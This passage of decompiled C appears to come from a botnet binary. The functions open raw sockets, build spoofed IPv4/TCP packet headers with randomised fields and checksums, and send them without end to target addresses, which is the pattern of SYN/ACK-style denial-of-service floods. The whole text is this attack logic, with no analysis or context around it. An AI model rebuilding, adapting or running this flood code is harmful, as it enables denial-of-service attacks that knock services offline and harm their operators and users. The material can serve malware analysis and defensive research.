            iVar22 = FUN_0005dbe8(puVar13[4]);
            iVar23 = FUN_0005dbe8(puVar13[5]);
            iVar24 = FUN_0005dbe8(puVar13[6]);
            iVar25 = FUN_0005dbe8(puVar13[7]);
            iVar26 = FUN_0005dbe8(puVar13[8]);
            iVar27 = FUN_0005dbe8(puVar13[9]);
            uVar33 = iVar18 + iVar19 + iVar20 + iVar21 + iVar22 + iVar23 + iVar24 + iVar25 + iVar26
                     + iVar27;
            if (0xffff < uVar33) {
              do {
                uVar33 = (uVar33 >> 0x10) + (uVar33 & 0xffff);
              } while (uVar33 >> 0x10 != 0);
            }
            uVar43 = *(uint *)(puVar13 + 6);
            puVar13[5] = ~(ushort)uVar33;
            uVar1 = puVar13[0xe];
            uVar2 = puVar13[0xf];
            uVar3 = puVar13[0x17];
            uVar4 = puVar13[0x1c];
            uVar5 = puVar13[0x1d];
            uVar6 = puVar13[0x10];
            uVar7 = puVar13[0x16];
            uVar8 = puVar13[0x14];
            uVar9 = puVar13[0x13];
            iVar18 = FUN_0005db10(*(undefined1 *)((int)puVar13 + 9));
            uVar32 = iVar39 + (uVar43 >> 0x10) + (uVar43 & 0xffff) + (uVar51 >> 0x10) +
                     (uVar51 & 0xffff) + iVar12 + iVar16 + (uVar47 & 0xffff) + (uint)uVar1 +
                     (uint)uVar2 + (uint)uVar6 + (uVar40 + uVar32 & 0xffff) + (uint)uVar9 +
                     (uint)uVar8 + iVar17 + (uint)uVar7 + (uint)uVar3 + (uVar53 & 0xffff) +
                     (uVar53 >> 0x10) + (uint)uVar4 + (uint)uVar5 + iVar18;
            if (0xffff < uVar32) {
              do {
                uVar32 = (uVar32 >> 0x10) + (uVar32 & 0xffff);
              } while (uVar32 >> 0x10 != 0);
            }
            puVar13[0x12] = ~(ushort)uVar32;
            uVar30 = FUN_0005dbe8(puVar13[1]);
            FUN_0005dc84(iVar11,puVar13,uVar30,0,puVar42 + 2,0x10);
            iVar12 = *(int *)(param_1 + 0xc);
            iVar48 = iVar48 + 1;
          } while (iVar48 < iVar12);
        }
        if (iVar28 != 0) {
          FUN_00063a98(iVar28);
          iVar12 = *(int *)(param_1 + 0xc);
        }
      } while( true );
    }
    FUN_00063784(iVar11);
  }
  FUN_0005b1f4(0);
  FUN_00060e90();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00040c98 @ 00040c98
// ---------------------------------------------------------

void FUN_00040c98(int param_1)

{
  ushort uVar1;
  ushort uVar2;
  ushort uVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  int iVar14;
  int iVar15;
  undefined2 *puVar16;
  uint uVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  int iVar22;
  int iVar23;
  int iVar24;
  int iVar25;
  int iVar26;
  int iVar27;
  int iVar28;
  int iVar29;
  int iVar30;
  undefined4 uVar31;
  char *pcVar32;
  uint uVar33;
  uint uVar34;
  int extraout_r2;
  uint uVar35;
  uint uVar36;
  uint uVar37;
  char *pcVar38;
  int iVar39;
  uint uVar40;
  uint *puVar41;
  uint uVar42;
  uint uVar43;
  uint uVar44;
  byte bVar45;
  uint uVar46;
  uint uVar47;
  int iVar48;
  uint uVar49;
  uint uVar50;
  uint uVar51;
  uint uVar52;
  uint uVar53;
  uint uVar54;
  uint local_70;
  uint local_6c;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  uint local_34;
  uint local_30;
  uint local_2c;
  undefined4 local_28;
  
  pcVar38 = *(char **)(param_1 + 0x18);
  if (pcVar38 == (char *)0x0) {
    iVar29 = 0;
    local_6c = 0;
    local_70 = 0;
    goto LAB_00040dfc;
  }
  local_6c = 0;
  local_70 = 0;
  if (*(int *)(param_1 + 0x10) < 1) {
LAB_00040d1c:
    local_6c = 0;
    iVar29 = *(int *)(param_1 + 0x10);
    if (iVar29 < 1) goto LAB_00040d88;
LAB_00040d44:
    iVar30 = 0;
    pcVar32 = pcVar38;
    do {
      if (*pcVar32 == '\x01') {
        if (*(undefined2 **)(pcVar38 + iVar30 * 0xc + 4) != (undefined2 *)0x0) {
          local_6c = FUN_0005dbe8(**(undefined2 **)(pcVar38 + iVar30 * 0xc + 4));
          goto LAB_00040d88;
        }
        break;
      }
      iVar30 = iVar30 + 1;
      pcVar32 = pcVar32 + 0xc;
    } while (iVar29 != iVar30);
    iVar29 = *(int *)(param_1 + 0x10);
    local_6c = 0;
  }
  else {
    iVar29 = 0;
    pcVar32 = pcVar38;
    do {
      if (*pcVar32 == '\0') {
        if (*(undefined2 **)(pcVar38 + iVar29 * 0xc + 4) != (undefined2 *)0x0) {
          local_70 = FUN_0005dbe8(**(undefined2 **)(pcVar38 + iVar29 * 0xc + 4));
          goto LAB_00040d1c;
        }
        break;
      }
      iVar29 = iVar29 + 1;
      pcVar32 = pcVar32 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar29);
    local_70 = 0;
    iVar29 = *(int *)(param_1 + 0x10);
    if (0 < iVar29) goto LAB_00040d44;
LAB_00040d88:
    iVar29 = *(int *)(param_1 + 0x10);
  }
  if (0 < iVar29) {
    iVar30 = 0;
    pcVar32 = pcVar38;
    do {
      if (*pcVar32 == '\t') {
        if (*(undefined4 **)(pcVar38 + iVar30 * 0xc + 4) != (undefined4 *)0x0) {
          iVar29 = FUN_0005dbe0(**(undefined4 **)(pcVar38 + iVar30 * 0xc + 4));
          goto LAB_00040dfc;
        }
        break;
      }
      iVar30 = iVar30 + 1;
      pcVar32 = pcVar32 + 0xc;
    } while (iVar29 != iVar30);
  }
  iVar29 = 0;
LAB_00040dfc:
  iVar30 = FUN_0005b388(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar30 != 0) && (iVar14 = FUN_0005ddb4(2,3,6), iVar14 != -1)) {
    local_28 = 1;
    iVar15 = FUN_0005dcb4(iVar14,0,3,&local_28,4);
    if (iVar15 != -1) {
      iVar15 = *(int *)(param_1 + 0xc);
      if (0 < iVar15) {
        iVar48 = 0;
        iVar39 = 0;
        do {
          iVar15 = *(int *)(param_1 + 0x14);
          puVar16 = (undefined2 *)FUN_0005b388(0x5e6,1);
          *(undefined2 **)(iVar30 + iVar39 * 4) = puVar16;
          FUN_00061b28(puVar16 + 5,0,0x5dc);
          uVar33 = DAT_000872b8;
          puVar16[2] = (short)DAT_000872d0 + (short)DAT_000872b8;
          uVar42 = DAT_000872c0 ^ DAT_000872d0;
          DAT_000872b8 = uVar42 ^ DAT_000872b8;
          puVar16[4] = 0x640;
          uVar40 = DAT_000872c4 ^ DAT_000872d4;
          *puVar16 = 0x45;
          uVar33 = DAT_000872c8 ^ uVar33;
          DAT_000872c8 = uVar33 ^ DAT_000872c0 << 0x11;
          uVar35 = DAT_000872cc ^ DAT_000872bc;
          DAT_000872d0 = uVar40 << 0xd | uVar42 >> 0x13;
          DAT_000872cc = uVar35 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
          DAT_000872d4 = uVar42 << 0xd | uVar40 >> 0x13;
          DAT_000872bc = uVar40 ^ DAT_000872bc;
          DAT_000872c0 = uVar33 ^ DAT_000872c0;
          DAT_000872c4 = uVar35 ^ DAT_000872c4;
          uVar13 = FUN_0005db10(0x40);
          puVar16[1] = uVar13;
          uVar13 = FUN_0005db10(0x4000);
          uVar31 = *(undefined4 *)(iVar15 + iVar48);
          puVar16[3] = uVar13;
          *(undefined4 *)(puVar16 + 8) = uVar31;
          uVar31 = FUN_00052090();
          uVar33 = DAT_000872c8;
          local_2c = DAT_000872c8;
          *(undefined4 *)(puVar16 + 6) = uVar31;
          if (local_6c == 0) {
            uVar42 = DAT_000872c0 ^ DAT_000872d0;
            local_30 = DAT_000872cc ^ DAT_000872bc ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
            uVar35 = DAT_000872c4 ^ DAT_000872d4;
            uVar40 = uVar35 ^ DAT_000872bc;
            uVar44 = uVar42 ^ DAT_000872b8;
            local_40 = uVar42 << 0xd | uVar35 >> 0x13;
            local_3c = uVar35 << 0xd | uVar42 >> 0x13;
            uVar42 = DAT_000872cc ^ DAT_000872bc ^ DAT_000872c4;
            uVar35 = DAT_000872d0 + DAT_000872b8 & 0xffff;
            local_2c = uVar33 ^ DAT_000872b8 ^ DAT_000872c0 << 0x11;
            uVar33 = uVar33 ^ DAT_000872b8 ^ DAT_000872c0;
          }
          else {
            local_30 = DAT_000872cc;
            local_3c = DAT_000872d0;
            uVar35 = local_6c;
            uVar40 = DAT_000872bc;
            uVar42 = DAT_000872c4;
            uVar33 = DAT_000872c0;
            local_40 = DAT_000872d4;
            uVar44 = DAT_000872b8;
          }
          uVar13 = FUN_0005db10(uVar35);
          puVar16[10] = uVar13;
          if (local_70 == 0) {
            uVar36 = local_30 ^ uVar40;
            uVar49 = uVar33 ^ local_3c;
            local_30 = uVar36 ^ (uVar42 << 0x11 | uVar33 >> 0xf);
            uVar35 = uVar42 ^ local_40;
            uVar43 = uVar49 ^ uVar44;
            local_40 = uVar49 << 0xd | uVar35 >> 0x13;
            uVar40 = uVar35 ^ uVar40;
            local_44 = uVar35 << 0xd | uVar49 >> 0x13;
            uVar35 = local_2c ^ uVar44;
            uVar42 = uVar36 ^ uVar42;
            local_2c = uVar35 ^ uVar33 << 0x11;
            uVar33 = uVar35 ^ uVar33;
            uVar35 = local_3c + uVar44 & 0xffff;
          }
          else {
            local_44 = local_3c;
            uVar35 = local_70;
            uVar43 = uVar44;
          }
          uVar13 = FUN_0005db10(uVar35);
          DAT_000872c8 = local_2c ^ uVar43 ^ uVar33 << 0x11;
          puVar16[0xb] = uVar13;
          uVar35 = uVar33 ^ local_44;
          puVar16[0x11] = (short)local_44 + (short)uVar43;
          DAT_000872b8 = uVar35 ^ uVar43;
          *(undefined4 *)(puVar16 + 0xc) = 0;
          *(undefined4 *)(puVar16 + 0xe) = 0;
          puVar16[0x13] = 0;
          DAT_000872c4 = local_30 ^ uVar40 ^ uVar42;
          DAT_000872cc = local_30 ^ uVar40 ^ (uVar42 << 0x11 | uVar33 >> 0xf);
          uVar42 = uVar42 ^ local_40;
          DAT_000872bc = uVar42 ^ uVar40;
          DAT_000872d4 = uVar35 << 0xd | uVar42 >> 0x13;
          DAT_000872d0 = uVar42 << 0xd | uVar35 >> 0x13;
          iVar48 = iVar48 + 0x18;
          DAT_000872c0 = local_2c ^ uVar43 ^ uVar33;
          puVar16[0x10] = puVar16[0x10] & 0xffbf | 0x2b0;
          iVar39 = iVar39 + 1;
          iVar15 = *(int *)(param_1 + 0xc);
        } while (iVar39 < iVar15);
      }
      do {
        if (0 < iVar15) {
          iVar39 = FUN_0005db10(0x2c);
          iVar48 = 0;
          do {
            puVar41 = (uint *)(*(int *)(param_1 + 0x14) + iVar48 * 0x18);
            if ((char)puVar41[1] == ' ') {
              local_34 = DAT_000872c8;
              uVar51 = *puVar41;
              uVar43 = DAT_000872c4;
              uVar36 = DAT_000872b8;
              uVar44 = DAT_000872c0;
              uVar17 = DAT_000872d0;
              uVar49 = DAT_000872bc;
              uVar34 = DAT_000872cc;
              uVar37 = DAT_000872d4;
            }
            else {
              bVar45 = 0x20 - (char)puVar41[1];
              uVar17 = FUN_0005db08(-1 << (uint)bVar45);
              uVar49 = DAT_000872d4;
              uVar36 = DAT_000872d0;
              uVar43 = DAT_000872cc;
              uVar44 = DAT_000872c8;
              uVar42 = DAT_000872c4;
              uVar40 = DAT_000872c0;
              uVar35 = DAT_000872bc;
              uVar33 = DAT_000872b8;
              uVar34 = puVar41[3];
              uVar51 = FUN_0005db08(DAT_000872d0 + DAT_000872b8 & ~(-1 << (uint)bVar45));
              uVar36 = uVar40 ^ uVar36;
              uVar51 = uVar51 | uVar34 & uVar17;
              uVar49 = uVar42 ^ uVar49;
              uVar37 = uVar36 << 0xd | uVar49 >> 0x13;
              uVar17 = uVar49 << 0xd | uVar36 >> 0x13;
              uVar43 = uVar43 ^ uVar35;
              uVar34 = uVar43 ^ (uVar42 << 0x11 | uVar40 >> 0xf);
              puVar41[3] = uVar51;
              uVar49 = uVar49 ^ uVar35;
              uVar44 = uVar44 ^ uVar33;
              *puVar41 = uVar51;
              local_34 = uVar44 ^ uVar40 << 0x11;
              uVar44 = uVar44 ^ uVar40;
              uVar36 = uVar36 ^ uVar33;
              uVar43 = uVar43 ^ uVar42;
            }
            uVar42 = uVar34 ^ uVar49 ^ uVar43;
            puVar16 = *(undefined2 **)(iVar30 + iVar48 * 4);
            puVar16[2] = (short)uVar17 + (short)uVar36;
            *(uint *)(puVar16 + 8) = uVar51;
            local_38 = uVar34 ^ uVar49 ^ (uVar43 << 0x11 | uVar44 >> 0xf);
            uVar17 = uVar44 ^ uVar17;
            uVar43 = uVar43 ^ uVar37;
            uVar49 = uVar43 ^ uVar49;
            uVar40 = uVar17 << 0xd | uVar43 >> 0x13;
            uVar35 = uVar43 << 0xd | uVar17 >> 0x13;
            uVar17 = uVar17 ^ uVar36;
            uVar36 = local_34 ^ uVar36;
            local_34 = uVar36 ^ uVar44 << 0x11;
            uVar36 = uVar36 ^ uVar44;
            uVar33 = local_6c;
            if (local_6c == 0) {
              uVar33 = local_38 ^ uVar49;
              uVar43 = uVar36 ^ uVar35;
              local_38 = uVar33 ^ (uVar42 << 0x11 | uVar36 >> 0xf);
              uVar44 = uVar42 ^ uVar40;
              uVar49 = uVar44 ^ uVar49;
              uVar40 = uVar43 << 0xd | uVar44 >> 0x13;
              uVar34 = local_34 ^ uVar17;
              local_34 = uVar34 ^ uVar36 << 0x11;
              uVar36 = uVar34 ^ uVar36;
              uVar42 = uVar33 ^ uVar42;
              uVar33 = uVar35 + uVar17 & 0xffff;
              uVar17 = uVar43 ^ uVar17;
              uVar35 = uVar44 << 0xd | uVar43 >> 0x13;
            }
            uVar13 = FUN_0005db10(uVar33);
            puVar16[10] = uVar13;
            if (local_70 == 0) {
              uVar34 = uVar36 ^ uVar35;
              uVar43 = local_38 ^ uVar49;
              uVar44 = uVar34 ^ uVar17;
              local_38 = uVar43 ^ (uVar42 << 0x11 | uVar36 >> 0xf);
              uVar33 = uVar42 ^ uVar40;
              uVar49 = uVar33 ^ uVar49;
              uVar40 = uVar34 << 0xd | uVar33 >> 0x13;
              uVar33 = uVar33 << 0xd | uVar34 >> 0x13;
              uVar42 = uVar43 ^ uVar42;
              uVar43 = local_34 ^ uVar17;
              local_34 = uVar43 ^ uVar36 << 0x11;
              uVar36 = uVar43 ^ uVar36;
              local_3c = uVar35 + uVar17 & 0xffff;
            }
            else {
              local_3c = local_70;
              uVar33 = uVar35;
              uVar44 = uVar17;
            }
            uVar35 = uVar36 ^ uVar33;
            uVar40 = uVar42 ^ uVar40;
            uVar51 = local_38 ^ uVar49 ^ uVar42;
            uVar34 = uVar51 ^ (uVar35 << 0xd | uVar40 >> 0x13);
            uVar17 = uVar40 << 0xd | uVar35 >> 0x13;
            uVar46 = local_34 ^ uVar44 ^ uVar36;
            uVar37 = uVar46 ^ uVar17;
            uVar35 = uVar35 ^ uVar44;
            uVar52 = uVar37 << 0xd | uVar34 >> 0x13;
            uVar43 = uVar37 ^ uVar35;
            uVar47 = uVar34 << 0xd | uVar37 >> 0x13;
            uVar34 = uVar34 ^ uVar40 ^ uVar49;
            FUN_00037550(uVar47 + uVar43,uVar52 + uVar34 + (uint)CARRY4(uVar47,uVar43),0xa1,0);
            iVar15 = FUN_0005db10(local_3c);
            puVar16[0x14] = 0x402;
            uVar17 = uVar17 + uVar35;
            *(uint *)(puVar16 + 0xc) = uVar17 & 0xffff;
            puVar16[0x11] = (short)(uVar33 + uVar44);
            puVar16[0xb] = (short)iVar15;
            iVar18 = FUN_0005db10(extraout_r2 + 0x514U & 0xffff);
            puVar16[5] = 0;
            *(undefined4 *)(puVar16 + 0x1a) = 0;
            *(undefined4 *)(puVar16 + 0x1c) = 0x7030301;
            *(undefined4 *)(puVar16 + 0x1e) = 0x1010222;
            *(undefined4 *)(puVar16 + 0x16) = 0xa080204;
            uVar35 = local_34 ^ uVar44 ^ uVar36 << 0x11 ^ uVar35;
            uVar37 = uVar35 ^ uVar46;
            uVar47 = uVar37 ^ uVar47;
            uVar40 = local_38 ^ uVar49 ^ (uVar42 << 0x11 | uVar36 >> 0xf) ^ uVar40 ^ uVar49;
            uVar53 = uVar40 ^ uVar51;
            uVar52 = uVar53 ^ uVar52;
            uVar49 = uVar35 ^ uVar46 << 0x11 ^ uVar43;
            uVar54 = uVar52 << 0xd | uVar47 >> 0x13;
            uVar42 = uVar49 ^ uVar37;
            uVar50 = uVar42 ^ uVar54;
            uVar43 = uVar47 ^ uVar43;
            DAT_000872b8 = uVar50 ^ uVar43;
            uVar35 = uVar40 ^ (uVar51 << 0x11 | uVar46 >> 0xf) ^ uVar34;
            uVar36 = uVar35 ^ uVar53;
            uVar40 = uVar36 ^ (uVar47 << 0xd | uVar52 >> 0x13);
            DAT_000872bc = uVar40 ^ uVar52 ^ uVar34;
            uVar49 = uVar49 ^ uVar37 << 0x11 ^ uVar43;
            DAT_000872c8 = uVar49 ^ uVar42 << 0x11;
            uVar35 = uVar35 ^ (uVar53 << 0x11 | uVar37 >> 0xf) ^ uVar52 ^ uVar34;
            DAT_000872cc = uVar35 ^ (uVar36 << 0x11 | uVar42 >> 0xf);
            DAT_000872c4 = uVar35 ^ uVar36;
            DAT_000872d0 = uVar40 << 0xd | uVar50 >> 0x13;
            DAT_000872d4 = uVar50 << 0xd | uVar40 >> 0x13;
            DAT_000872c0 = uVar49 ^ uVar42;
            uVar54 = uVar54 + uVar43;
            puVar16[0x15] = (short)iVar18;
            *(uint *)(puVar16 + 0x18) = uVar54;
            iVar19 = FUN_0005dbe8(*puVar16);
            iVar20 = FUN_0005dbe8(puVar16[1]);
            iVar21 = FUN_0005dbe8(puVar16[2]);
            iVar22 = FUN_0005dbe8(puVar16[3]);
            iVar23 = FUN_0005dbe8(puVar16[4]);
            iVar24 = FUN_0005dbe8(puVar16[5]);
            iVar25 = FUN_0005dbe8(puVar16[6]);
            iVar26 = FUN_0005dbe8(puVar16[7]);
            iVar27 = FUN_0005dbe8(puVar16[8]);
            iVar28 = FUN_0005dbe8(puVar16[9]);
            uVar35 = iVar19 + iVar20 + iVar21 + iVar22 + iVar23 + iVar24 + iVar25 + iVar26 + iVar27
                     + iVar28;
            if (0xffff < uVar35) {
              do {
                uVar35 = (uVar35 >> 0x10) + (uVar35 & 0xffff);
              } while (uVar35 >> 0x10 != 0);
            }
            uVar42 = *(uint *)(puVar16 + 6);
            uVar40 = *(uint *)(puVar16 + 8);
            puVar16[5] = ~(ushort)uVar35;
            uVar1 = puVar16[10];
            uVar2 = puVar16[0xf];
            uVar3 = puVar16[0xe];
            uVar4 = puVar16[0x1d];
            uVar5 = puVar16[0x10];
            uVar6 = puVar16[0x13];
            uVar7 = puVar16[0x1c];
            uVar8 = puVar16[0x14];
            uVar9 = puVar16[0x16];
            uVar10 = puVar16[0x1e];
            uVar11 = puVar16[0x17];
            uVar12 = puVar16[0x1f];
            iVar19 = FUN_0005db10(*(undefined1 *)((int)puVar16 + 9));
            uVar33 = iVar39 + (uVar42 >> 0x10) + (uVar42 & 0xffff) + (uVar40 >> 0x10) +
                     (uVar40 & 0xffff) + (uint)uVar1 + iVar15 + (uVar17 & 0xffff) + (uint)uVar3 +
                     (uint)uVar2 + (uint)uVar5 + (uVar33 + uVar44 & 0xffff) + (uint)uVar6 +
                     (uint)uVar8 + iVar18 + (uint)uVar9 + (uint)uVar11 + (uVar54 & 0xffff) +
                     (uVar54 >> 0x10) + (uint)uVar7 + (uint)uVar4 + (uint)uVar10 + (uint)uVar12 +
                     iVar19;
            if (0xffff < uVar33) {
              do {
                uVar33 = (uVar33 >> 0x10) + (uVar33 & 0xffff);
              } while (uVar33 >> 0x10 != 0);
            }
            puVar16[0x12] = ~(ushort)uVar33;
            uVar31 = FUN_0005dbe8(puVar16[1]);
            FUN_0005dc84(iVar14,puVar16,uVar31,0,puVar41 + 2,0x10);
            iVar48 = iVar48 + 1;
            iVar15 = *(int *)(param_1 + 0xc);
          } while (iVar48 < iVar15);
        }
        if (iVar29 != 0) {
          FUN_00063a98(iVar29);
          iVar15 = *(int *)(param_1 + 0xc);
        }
      } while( true );
    }
    FUN_00063784(iVar14);
  }
  FUN_0005b1f4(0);
  FUN_00060e90();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_000417f4 @ 000417f4
// ---------------------------------------------------------

void FUN_000417f4(int param_1)

{
  undefined2 uVar1;
  undefined2 uVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  undefined2 *puVar6;
  uint uVar7;
  undefined4 uVar8;
  uint uVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  char *pcVar20;
  uint uVar21;
  char *pcVar22;
  int iVar23;
  uint uVar24;
  ushort *puVar25;
  ushort *puVar26;
  uint uVar27;
  uint uVar28;
  uint uVar29;
  uint uVar30;
  int iVar31;
  uint uVar32;
  undefined2 *puVar33;
  byte bVar34;
  uint uVar35;
  uint uVar36;
  int iVar37;
  uint uVar38;
  uint uVar39;
  uint uVar40;
  undefined8 uVar41;
  undefined1 auVar42 [16];
  uint local_58;
  uint local_54;
  uint local_3c;
  uint local_38;
  uint local_34;
  uint local_30;
  uint local_2c;
  undefined4 local_28;
  
  pcVar22 = *(char **)(param_1 + 0x18);
  if (pcVar22 == (char *)0x0) {
    iVar18 = 0;
    local_54 = 0;
    local_58 = 0;
    goto LAB_00041958;
  }
  local_54 = 0;
  local_58 = 0;
  if (*(int *)(param_1 + 0x10) < 1) {
LAB_00041878:
    local_54 = 0;
    iVar18 = *(int *)(param_1 + 0x10);
    if (iVar18 < 1) goto LAB_000418e4;
LAB_000418a0:
    iVar19 = 0;
    pcVar20 = pcVar22;
    do {
      if (*pcVar20 == '\x01') {
        if (*(undefined2 **)(pcVar22 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          local_54 = FUN_0005dbe8(**(undefined2 **)(pcVar22 + iVar19 * 0xc + 4));
          goto LAB_000418e4;
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar20 = pcVar20 + 0xc;
    } while (iVar18 != iVar19);
    iVar18 = *(int *)(param_1 + 0x10);
    local_54 = 0;
  }
  else {
    iVar18 = 0;
    pcVar20 = pcVar22;
    do {
      if (*pcVar20 == '\0') {
        if (*(undefined2 **)(pcVar22 + iVar18 * 0xc + 4) != (undefined2 *)0x0) {
          local_58 = FUN_0005dbe8(**(undefined2 **)(pcVar22 + iVar18 * 0xc + 4));
          goto LAB_00041878;
        }
        break;
      }
      iVar18 = iVar18 + 1;
      pcVar20 = pcVar20 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar18);
    local_58 = 0;
    iVar18 = *(int *)(param_1 + 0x10);
    if (0 < iVar18) goto LAB_000418a0;
LAB_000418e4:
    iVar18 = *(int *)(param_1 + 0x10);
  }
  if (0 < iVar18) {
    iVar19 = 0;
    pcVar20 = pcVar22;
    do {
      if (*pcVar20 == '\t') {
        if (*(undefined4 **)(pcVar22 + iVar19 * 0xc + 4) != (undefined4 *)0x0) {
          iVar18 = FUN_0005dbe0(**(undefined4 **)(pcVar22 + iVar19 * 0xc + 4));
          goto LAB_00041958;
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar20 = pcVar20 + 0xc;
    } while (iVar18 != iVar19);
  }
  iVar18 = 0;
LAB_00041958:
  iVar19 = FUN_0005b388(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar19 != 0) && (iVar3 = FUN_0005ddb4(2,3,6), iVar3 != -1)) {
    local_28 = 1;
    iVar4 = FUN_0005dcb4(iVar3,0,3,&local_28,4);
    if (iVar4 != -1) {
      iVar4 = *(int *)(param_1 + 0xc);
      if (0 < iVar4) {
        uVar1 = FUN_0005db10(0x28);
        iVar37 = 0;
        iVar23 = 0;
        do {
          iVar4 = *(int *)(param_1 + 0x14);
          puVar6 = (undefined2 *)FUN_0005b388(0x5e6,1);
          *(undefined2 **)(iVar19 + iVar23 * 4) = puVar6;
          FUN_00061b28(puVar6 + 5,0,0x5dc);
          uVar21 = DAT_000872bc;
          uVar7 = DAT_000872b8;
          uVar24 = DAT_000872c0 ^ DAT_000872d0;
          DAT_000872b8 = uVar24 ^ DAT_000872b8;
          uVar27 = DAT_000872c4 ^ DAT_000872d4;
          DAT_000872bc = uVar27 ^ DAT_000872bc;
          puVar6[1] = uVar1;
          uVar30 = DAT_000872c8 ^ uVar7;
          *puVar6 = 0x45;
          uVar7 = DAT_000872d0 + uVar7;
          uVar21 = DAT_000872cc ^ uVar21;
          DAT_000872c8 = uVar30 ^ DAT_000872c0 << 0x11;
          DAT_000872d0 = uVar27 << 0xd | uVar24 >> 0x13;
          DAT_000872d4 = uVar24 << 0xd | uVar27 >> 0x13;
          DAT_000872cc = uVar21 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
          DAT_000872c0 = uVar30 ^ DAT_000872c0;
          DAT_000872c4 = uVar21 ^ DAT_000872c4;
          uVar2 = FUN_0005db10(uVar7 & 0xffff);
          puVar6[2] = uVar2;
          *(undefined1 *)(puVar6 + 4) = 0x40;
          uVar2 = FUN_0005db10(0x4000);
          puVar6[3] = uVar2;
          *(undefined1 *)((int)puVar6 + 9) = 6;
          uVar8 = FUN_00052090();
          *(undefined4 *)(puVar6 + 6) = uVar8;
          *(undefined4 *)(puVar6 + 8) = *(undefined4 *)(iVar4 + iVar37);
          if (local_54 == 0) {
            local_30 = DAT_000872cc ^ DAT_000872bc ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
            uVar7 = DAT_000872c4 ^ DAT_000872d4;
            uVar21 = DAT_000872c0 ^ DAT_000872d0;
            uVar24 = uVar21 ^ DAT_000872b8;
            uVar30 = uVar7 ^ DAT_000872bc;
            uVar5 = DAT_000872cc ^ DAT_000872bc ^ DAT_000872c4;
            local_2c = uVar21 << 0xd | uVar7 >> 0x13;
            uVar21 = uVar7 << 0xd | uVar21 >> 0x13;
            local_3c = DAT_000872c8 ^ DAT_000872b8 ^ DAT_000872c0 << 0x11;
            uVar27 = DAT_000872c8 ^ DAT_000872b8 ^ DAT_000872c0;
            uVar7 = DAT_000872d0 + DAT_000872b8 & 0xffff;
          }
          else {
            local_3c = DAT_000872c8;
            local_2c = DAT_000872d4;
            local_30 = DAT_000872cc;
            uVar7 = local_54;
            uVar21 = DAT_000872d0;
            uVar27 = DAT_000872c0;
            uVar24 = DAT_000872b8;
            uVar30 = DAT_000872bc;
            uVar5 = DAT_000872c4;
          }
          uVar2 = FUN_0005db10(uVar7);
          puVar6[10] = uVar2;
          uVar7 = local_58;
          if (local_58 == 0) {
            uVar40 = uVar27 ^ uVar21;
            uVar7 = local_30 ^ uVar30;
            local_30 = uVar7 ^ (uVar5 << 0x11 | uVar27 >> 0xf);
            uVar28 = uVar5 ^ local_2c;
            uVar5 = uVar7 ^ uVar5;
            uVar30 = uVar28 ^ uVar30;
            local_2c = uVar40 << 0xd | uVar28 >> 0x13;
            uVar7 = local_3c ^ uVar24;
            local_3c = uVar7 ^ uVar27 << 0x11;
            uVar27 = uVar7 ^ uVar27;
            uVar7 = uVar21 + uVar24 & 0xffff;
            uVar24 = uVar40 ^ uVar24;
            uVar21 = uVar28 << 0xd | uVar40 >> 0x13;
          }
          uVar2 = FUN_0005db10(uVar7);
          puVar6[0xb] = uVar2;
          DAT_000872c8 = local_3c ^ uVar24 ^ uVar27 << 0x11;
          uVar7 = uVar27 ^ uVar21;
          DAT_000872b8 = uVar7 ^ uVar24;
          DAT_000872c4 = local_30 ^ uVar30 ^ uVar5;
          DAT_000872cc = local_30 ^ uVar30 ^ (uVar5 << 0x11 | uVar27 >> 0xf);
          uVar5 = uVar5 ^ local_2c;
          DAT_000872bc = uVar5 ^ uVar30;
          DAT_000872d4 = uVar7 << 0xd | uVar5 >> 0x13;
          DAT_000872d0 = uVar5 << 0xd | uVar7 >> 0x13;
          DAT_000872c0 = local_3c ^ uVar24 ^ uVar27;
          uVar8 = FUN_0005db10(uVar21 + uVar24 & 0xffff);
          *(undefined4 *)(puVar6 + 0xc) = uVar8;
          puVar6[0x10] = puVar6[0x10] & 0xc00f | 0x250;
          uVar2 = FUN_0005db10(0xfaf0);
          iVar4 = *(int *)(param_1 + 0xc);
          iVar37 = iVar37 + 0x18;
          iVar23 = iVar23 + 1;
          puVar6[0x11] = uVar2;
        } while (iVar23 < iVar4);
      }
      do {
        if (0 < iVar4) {
          iVar23 = 0;
          do {
            iVar37 = *(int *)(param_1 + 0x14);
            iVar4 = iVar37 + iVar23 * 0x18;
            if (*(char *)(iVar4 + 4) != ' ') {
              bVar34 = 0x20 - *(char *)(iVar4 + 4);
              uVar7 = FUN_0005db08(-1 << (uint)bVar34);
              uVar30 = DAT_000872c0 ^ DAT_000872d0;
              uVar5 = DAT_000872c4 ^ DAT_000872d4;
              uVar28 = DAT_000872c8 ^ DAT_000872b8;
              uVar24 = DAT_000872cc ^ DAT_000872bc;
              DAT_000872c8 = uVar28 ^ DAT_000872c0 << 0x11;
              DAT_000872d4 = uVar30 << 0xd | uVar5 >> 0x13;
              DAT_000872cc = uVar24 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
              uVar27 = *(uint *)(iVar4 + 0xc);
              uVar21 = DAT_000872d0 + DAT_000872b8;
              DAT_000872b8 = uVar30 ^ DAT_000872b8;
